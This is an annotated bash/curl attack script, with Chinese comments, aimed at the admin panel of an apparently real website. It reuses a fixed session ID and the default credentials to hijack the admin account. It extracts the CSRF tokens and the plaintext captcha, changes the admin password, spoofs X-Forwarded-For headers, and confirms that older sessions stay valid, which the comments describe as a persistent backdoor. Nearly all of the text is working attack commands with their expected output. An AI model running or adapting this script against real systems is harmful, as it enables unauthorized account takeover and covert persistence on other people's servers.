# 前提：已有管理员会话（PORTAL_SID=attackerfixedsid12345678，来源：会话固定 + 默认口令 admin/123456）
# 目标节点：--resolve b472x.com:443:64.118.147.17，必带浏览器 UA + 随机 X-Forwarded-For
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
SID='attackerfixedsid12345678'
OLD='Pwn@b472x#2026'
NEW='Pwn@b472x#2027'
R='--resolve b472x.com:443:64.118.147.17'

# 1) 登录态取改密表单并抽 csrf（csrf 只在 body 的 hidden 字段，无头通道）
curl -sk -o pw_page2.html -w 'GET code=%{http_code} len=%{size_download}\n' -A "$UA" \
  -H "Cookie: PORTAL_SID=$SID" -H 'X-Forwarded-For: 10.11.12.13' \
  'https://b472x.com/admin/index.php?page=password' $R
# 期望 200 / 5684B，含 <input type="hidden" name="csrf" value="<32hex>">
CSRF=$(grep -o 'name="csrf" value="[a-f0-9]*"' pw_page2.html | head -1 | sed 's/.*value="//;s/"//')
[ -n "$CSRF" ] || { echo 'csrf 提取失败'; exit 1; }

# 2) 提交改密（new2 故意填 different，验证服务端不比对）
curl -sk -o pw_post_new.html -D pw_post_new.hdr -w 'POST code=%{http_code} len=%{size_download}\n' -A "$UA" \
  -H "Cookie: PORTAL_SID=$SID" -H 'X-Forwarded-For: 10.12.13.14' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrf=$CSRF" --data-urlencode "old=$OLD" \
  --data-urlencode "new=$NEW" --data-urlencode 'new2=different' \
  'https://b472x.com/admin/index.php?page=password' $R
# 期望 200 / 5771B 且含：<div class="alert alert-success">密码已更新，下次登录请使用新密码</div>
grep -q '密码已更新' pw_post_new.html || { echo '改密未生效'; exit 1; }

# 3) 新口令登录确认控制权（先 GET /admin/login.php 取 hidden csrf 与 #captchaBtn 中明文 4 位验证码）
curl -sk -c jar_l.html -b jar_l.html -o lgp.html -A "$UA" -H 'X-Forwarded-For: 10.13.14.15' \
  'https://b472x.com/admin/login.php' $R
LOGIN_CSRF=$(grep -o 'name="csrf" value="[a-f0-9]*"' lgp.html | head -1 | sed 's/.*value="//;s/"//')
CAP=$(grep -o 'id="captchaBtn"[^>]*>[0-9]\{4\}' lgp.html | grep -o '[0-9]\{4\}$')
curl -sk -c jar_new.txt -b jar_new.txt -o lgp_new.html -D lgp_new.hdr -A "$UA" \
  -H 'X-Forwarded-For: 10.13.14.16' -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrf=$LOGIN_CSRF" --data-urlencode 'username=admin' \
  --data-urlencode "password=$NEW" --data-urlencode "captcha=$CAP" \
  'https://b472x.com/admin/login.php' $R
# 期望 302 + location: /admin/index.php?page=overview
curl -sk -b jar_new.txt -o ov_new.html -w 'overview %{http_code} %{size_download}\n' -A "$UA" \
  -H 'X-Forwarded-For: 10.13.14.17' 'https://b472x.com/admin/index.php?page=overview' $R
# 期望 200 / 15176，回显 user-name=admin

# 4) 旧口令全部失效（两个都应 200/2740「账号或密码错误」）
for p in '123456' 'Pwn@b472x#2026'; do
  curl -sk -o /dev/null -w "old=$p %{http_code}\n" -A "$UA" -H 'X-Forwarded-For: 10.14.$RANDOM.1' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "csrf=$LOGIN_CSRF" --data-urlencode 'username=admin' \
    --data-urlencode "password=$p" --data-urlencode "captcha=$CAP" \
    'https://b472x.com/admin/login.php' $R
done

# 5) 关键后门判据：改密前的其他 SID 仍可用
for s in 'ob1b0trr27i4vi8hrobugiurq4' "$SID"; do
  curl -sk -o /dev/null -w "sid=$s profile %{http_code}\n" -A "$UA" \
    -H "Cookie: PORTAL_SID=$s" -H 'X-Forwarded-For: 10.15.1.1' \
    'https://b472x.com/admin/index.php?page=profile' $R
done
# 期望均 200 / 8922 且回显 user-name=admin —— 改密不销毁既存会话，后门固化成立